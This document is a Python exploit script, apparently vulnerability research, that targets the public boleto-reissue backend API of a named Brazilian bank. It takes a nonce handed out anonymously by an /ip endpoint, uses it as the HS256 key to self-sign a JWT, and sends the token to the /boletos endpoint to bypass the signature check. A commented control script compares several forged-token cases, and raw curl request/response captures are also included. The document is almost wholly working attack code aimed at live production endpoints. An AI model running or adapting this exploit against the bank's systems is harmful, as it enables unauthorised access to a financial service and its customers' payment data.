#!/usr/bin/env python3
# Segunda-via-boleto BFF：/ip 匿名下发 nonce 作为 HS256 密钥 → 客户端自签 JWT 绕过签名层
# 依赖: pip install pyjwt
import json, time, urllib.request, urllib.error, os, jwt

B   = "https://api-gw.sicredi.com.br/api/v1/public/cobranca-emissao-segunda-via-bff"
ORI = "https://segunda-via-boleto.app.sicredi.com.br"
UA  = os.environ.get("ARTEX_UA", "curl/8.0")

def req(url, data=None, hdr=None):
    h = {"User-Agent": UA, "Origin": ORI, "Referer": ORI + "/",
         "Accept": "application/json, text/plain, */*"}
    if hdr:
        h.update(hdr)
    r = urllib.request.Request(url, data=data, headers=h)
    try:
        with urllib.request.urlopen(r, timeout=30) as resp:
            return resp.status, dict(resp.headers), resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, dict(e.headers), e.read().decode("utf-8", "replace")

# 1. 匿名取 {ip, nonce}，nonce 即 HS256 签名密钥
st, _, body = req(B + "/ip")
print("[/ip]", st, body[:200])
j = json.loads(body); nonce = j["nonce"]; ip = j["ip"]

# 2. 本地用 nonce 作 HS256 密钥自签 JWT
payload = {"ip": ip, "captchaV3Token": "dummy",
           "infoBoleto": {"cpfCnpjPagador": "00000000000",
                          "cpfCnpjBeneficiario": "00000000000",
                          "nossoNumero": "12345678901",
                          "linhaDigitavel": "00000000000000000000000000000000000000000000000"}}
tok = jwt.encode(payload, nonce, algorithm="HS256")
print("[jwt]", tok[:80], "...")

# 3. 用它打 /boletos：期望 400 + reCAPTCHA 业务错误（= 签名层已穿透）
time.sleep(3)
st, h, body = req(B + "/boletos", hdr={"Authorization": "Bearer " + tok, "X-Nonce": nonce})
print("[/boletos]", st)
print(body[:1500])

# ---------------------------------------------------------------------------
# 对照组脚本 svb_ctrl.py（同目录）——用于证明「唯独自签+正确 nonce 能穿透」：
# import json, urllib.request, jwt, os
# B   = "https://api-gw.sicredi.com.br/api/v1/public/cobranca-emissao-segunda-via-bff"
# ORI = "https://segunda-via-boleto.app.sicredi.com.br"
# UA  = os.environ.get("ARTEX_UA","curl/8.0")
# def req(url,data=None,hdr=None):
#     h={"User-Agent":UA,"Origin":ORI,"Referer":ORI+"/"}
#     if hdr:h.update(hdr)
#     r=urllib.request.Request(url,data=data,headers=h)
#     try:
#         with urllib.request.urlopen(r,timeout=30) as x:return x.status,x.read().decode("utf-8","replace")
#     except urllib.error.HTTPError as e:return e.code,e.read().decode("utf-8","replace")
# import time
# for _ in range(5):
#     st,b=req(B+"/ip")
#     if st==200 and b.strip().startswith("{"): break
#     time.sleep(4)
# print("[/ip]",st,b[:120])
# j=json.loads(b); nonce=j["nonce"]; ip=j["ip"]
# pay={"ip":ip,"captchaV3Token":"x","infoBoleto":{"cpfCnpjPagador":"00000000000","cpfCnpjBeneficiario":"00000000000","nossoNumero":"1","linhaDigitavel":"0"}}
# good=jwt.encode(pay,nonce,algorithm="HS256")
# A: no auth at all
# print("A no-auth      :", req(B+"/boletos")[0], req(B+"/boletos")[1][:130])
# B: wrong key signature
# bad=jwt.encode(pay,"WRONGKEY_WRONGKEY_WRONGKEY_123",algorithm="HS256")
# s,b=req(B+"/boletos",hdr={"Authorization":"Bearer "+bad,"X-Nonce":nonce}); print("B bad-sig      :",s,b[:130])
# C: good sig, mismatched X-Nonce
# s,b=req(B+"/boletos",hdr={"Authorization":"Bearer "+good,"X-Nonce":"AAAA"}); print("C nonce-mismatch:",s,b[:130])
# D: good sig, correct nonce, garbage bearer
# s,b=req(B+"/boletos",hdr={"Authorization":"Bearer garbage","X-Nonce":nonce}); print("D garbage-bearer:",s,b[:130])
# E: good sig correct
# s,b=req(B+"/boletos",hdr={"Authorization":"Bearer "+good,"X-Nonce":nonce}); print("E good-sig     :",s,b[:160])

# ---------------------------------------------------------------------------
# 原始报文对照（curl）
# $ curl -sS --noproxy '*' -i \
#     -H 'Origin: https://segunda-via-boleto.app.sicredi.com.br' \
#     -H 'Referer: https://segunda-via-boleto.app.sicredi.com.br/' \
#     'https://api-gw.sicredi.com.br/api/v1/public/cobranca-emissao-segunda-via-bff/ip'
# HTTP/1.1 200 OK
# {"ip":"<REDACTED>","nonce":"<REDACTED>"}
#
# GET /api/v1/public/cobranca-emissao-segunda-via-bff/boletos HTTP/1.1
# Host: api-gw.sicredi.com.br
# Origin: https://segunda-via-boleto.app.sicredi.com.br
# Authorization: Bearer <自签HS256 JWT>
# X-Nonce: <同次 /ip 返回的 nonce>
#
# HTTP/1.1 400
# {"timestamp":"...","status":400,"error":"Bad Request",
#  "message":"O reCAPTCHA v3 informado não é válido, está expirado ou o score é baixo. Tente novamente.",
#  "path":"/v1/boletos"}